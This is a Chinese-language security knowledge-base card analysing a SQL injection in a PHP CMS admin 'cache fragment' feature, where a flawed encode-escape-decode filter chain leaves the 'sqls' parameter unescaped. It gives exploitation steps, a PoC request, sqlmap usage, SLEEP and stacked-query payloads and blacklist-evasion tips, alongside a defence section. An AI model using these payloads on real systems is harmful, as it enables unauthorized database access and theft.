---
id: web-generic-sqli-htmlspecialchars-addslashes-decode-where-injection
title: 后台 SQL 片段 sqls 参数：htmlspecialchars 后再 addslashes 等于没转义，decode 还原引号注入 WHERE
type: scenario
domain: web
path: web/generic/sqli
technique: htmlspecialchars-addslashes-decode-quote-restore-sqli
tags:
- web
- sqli
- php
- code-audit
- addslashes
- htmlspecialchars
- admin-panel
- blacklist
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V888
  verified_at: '2026-11-17T03:42:03+08:00'
  notes: 已对照原文与12张远程图核对：format_param 中 SafeFilter→htmlspecialchars(ENT_QUOTES)→addslashes 顺序、addcache 中 stripos 五关键字黑名单、htmlspecialchars_decode 还原引号后拼接 findSql 均与源码截图一致。纠正提取员误判：文末阿里云图（20210820151702）实为 sqlmap 输出，已确认 MySQL>=5.0.12 堆叠/时间/布尔盲注，Payload sqls=432;SELECT SLEEP(5)#，Apache 2.4.23/PHP 5.6.27；卡内已补入并替换“未贴 sqlmap 输出”的错误说明。拖库未展示。
url: /docs/web/generic/sqli/web-generic-sqli-htmlspecialchars-addslashes-decode-where-injection/
draft: false
kb_aliases:
- sqls 参数注入
- htmlspecialchars_decode 引号还原注入
- addslashes 对实体无效
- 后台 SQL 片段注入
- 黑名单 stripos 五关键字绕过
---

## 一句话结论

后台“碎片/缓存”功能的 `sqls` 参数先经 `SafeFilter` → `htmlspecialchars(ENT_QUOTES)` → `addslashes` 过滤链，但 addslashes 执行时引号已变成 `&#039;`/`&quot;` 实体、根本没有可转义的引号；随后拼接前又调用 `htmlspecialchars_decode($sqls, ENT_QUOTES)`，把实体还原成裸引号，于是引号转义完全失效，`sqls` 被直接拼进 `WHERE 1=1 AND ...` 造成 SQL 注入；黑名单只 stripos 拦截 update/delete/insert/drop/truncate 五个词，SELECT 型 payload 全部放行。

## 原理

- 过滤链（`FrPHP/common/Functions.php`）：
  ```php
  function format_param($value=null,$int=0,$default=false){
    switch($int){
      case 1:
        $value = SafeFilter($value);                      // 仅替换控制字符与 script/javascript 片段
        $value = htmlspecialchars(trim($value), ENT_QUOTES); // 引号先变成 &quot; / &#039;
        if(version_compare(PHP_VERSION,'7.4','>=')){ $value = addslashes($value); }
        else { if(!get_magic_quotes_gpc()) $value = addslashes($value); }
        return $value;
      ...
  ```
- 关键陷阱：`addslashes` 在 `htmlspecialchars` **之后**执行，此时字符串里的 `'`/`"` 已经是 `&#039;`/`&quot;` 文本，不含可转义的引号字符，addslashes 不会加任何反斜杠。
- 业务层拼接前又做反向解码（`SystemController::addcache()`）：
  ```php
  $sqls = $data['sqls'] ? ' and '.$data['sqls'] : '';
  $where = ' where 1=1 '.$tid.htmlspecialchars_decode($sqls, ENT_QUOTES);
  $sql = "select * from ".DB_PREFIX.$data['mods'].$where.$orderby.$limit;
  $result = M()->findSql($sql);
  ```
  `htmlspecialchars_decode` 把 `&#039;` 还原为 `'`，裸引号重新出现在 SQL 里——编码、转义、解码三步互相抵消，最终等价于未过滤。
- 黑名单只检查五个写操作关键字：
  ```php
  if(stripos($data['sqls'],'update')!==false || stripos($data['sqls'],'delete')!==false
     || stripos($data['sqls'],'insert')!==false || stripos($data['sqls'],'drop')!==false
     || stripos($data['sqls'],'truncate')!==false){ jsonReturn(array('code'=>1,'msg'=>'非法操作')); }
  ```
  只要 payload 不含这五个词就不会触发“非法操作”，`and` 条件、子查询、时间函数均可使用。
- 权限边界：接口为后台 `admin.php?m=sys&f=addcache.html`，攻击者需具备该后台功能权限；危害是突破“仅允许查询片段”的限制，读取任意库表（如口令哈希），进一步利用取决于数据库账号权限。
- 实测指纹（原文文末 sqlmap 输出）：后端 MySQL >= 5.0.12，Web 服务器 Apache 2.4.23 / PHP 5.6.27（走 `get_magic_quotes_gpc` 分支但 addslashes 仍对实体无效）；sqlmap 确认 boolean-based blind、time-based blind 与 stacked queries，Payload 形如 `sqls=432;SELECT SLEEP(5)#`。

## 触发条件

- 应用存在后台 SQL 片段/缓存配置功能，用户输入作为 WHERE 片段拼进查询。
- 过滤链先编码后转义、拼接前再解码（顺序错误），或黑名单只列少量关键字。
- 攻击者可登录后台并访问该功能；数据库账号可读目标库表。

## 利用步骤

1. 后台打开“碎片”添加页，随意填写并保存，抓包得到 `POST /admin.php?m=sys&f=addcache.html`：
   ```http
   go=1&title=test&field=test&molds=article&tid=0&isall=1&sqls=1&orders=id+desc&limits=10&times=720
   ```
2. 在 `sqls` 中加入引号和时间条件验证注入，如 `sqls=(select sleep(5))`，观察响应是否延迟；不含黑名单关键字。
3. 用 sqlmap 标记注入点：
   ```bash
   sqlmap -r addcache.txt -p sqls --dbms=mysql --technique=T
   # 原文实测命中：Type: stacked queries / Title: MySQL >= 5.0.12 stacked queries (comment)
   # Payload: sqls=432;SELECT SLEEP(5)#
   # 另有 boolean-based blind、time-based blind（MySQL >= 5.0.12）
   ```
4. 枚举库表/拖取数据；评估 SELECT 型文件写入（`INTO OUTFILE`，需 FILE 权限与 secure_file_priv 允许）等进一步利用。
5. 注意 payload 中避免出现 update/delete/insert/drop/truncate 子串（包括字段名/注释中的无关子串），否则触发“非法操作”。

## PoC

```http
POST /admin.php?m=sys&f=addcache.html HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
X-Requested-With: XMLHttpRequest
Cookie: PHPSESSID=<admin session>

go=1&title=test&field=test&molds=article&tid=0&isall=1&sqls=(select sleep(5))&orders=id+desc&limits=10&times=720
```

```sql
-- 拼接后的查询（tid 为空时）
select * from <prefix>article where 1=1  and (select sleep(5)) order by id desc limit 10
-- 原文 sqlmap 实际验证的堆叠载荷
select * from <prefix>article where 1=1  and 432;SELECT SLEEP(5)# order by id desc limit 10
```

> 原文文末（阿里云远程图）展示了 sqlmap 实际输出：`Parameter: sqls (POST)`，`Type: stacked queries / Title: MySQL >= 5.0.12 stacked queries (comment)`，`Payload: ...&sqls=432;SELECT SLEEP(5)#...`，以及 boolean-based blind、time-based blind 和 `back-end DBMS: MySQL >= 5.0.12`。注入已实测确认，拖库/文件写入未展示。

## 变体与关联

- 变体：任何“先 htmlspecialchars 后 addslashes 再 htmlspecialchars_decode”的链路都等于未转义；同理适用于 XSS（解码后输出）与 SQL 拼接。
- 变体：黑名单仅用 `stripos` 列少量关键字时，可用大小写/注释/等价函数改写绕过；SELECT 型注入不触发写关键字黑名单。
- 关联：[[web-generic-sqli-stripslashes-cancel-addslashes]]——另一类“转义被后续处理抵消”的注入（stripslashes 删除反斜杠）。
- 关联：[[web-generic-sqli-admin-report-sql-editor-xp-cmdshell]]——后台 SQL 编辑器类功能的高危利用（任意 SQL → 命令执行）。
- 关联：[[web-generic-xss-yxcms-html-in-html-out-decode-stored-xss]]——同样因 `htmlspecialchars_decode` 还原实体导致过滤失效（XSS 方向）。
- 边界：后台功能仅高权限可达、数据库账号只读且无 FILE 权限时，危害限于数据读取；若参数化查询或拼接前不再解码则失效。

## 检测与防御

- 过滤顺序应为先转义/编码一次并在最终输出上下文保持一致性，禁止“编码→转义→解码”混用；SQL 拼接一律参数化查询，WHERE 片段功能做语法白名单（仅允许列名/比较符）。
- 后台高危功能加二次鉴权与审计；数据库账号最小权限（禁用 FILE、INTO OUTFILE）。
- 检测：`sqls` 等参数出现括号子查询、sleep/benchmark、引号与注释符；响应时间异常；后台配置中出现非预期 SQL 片段。
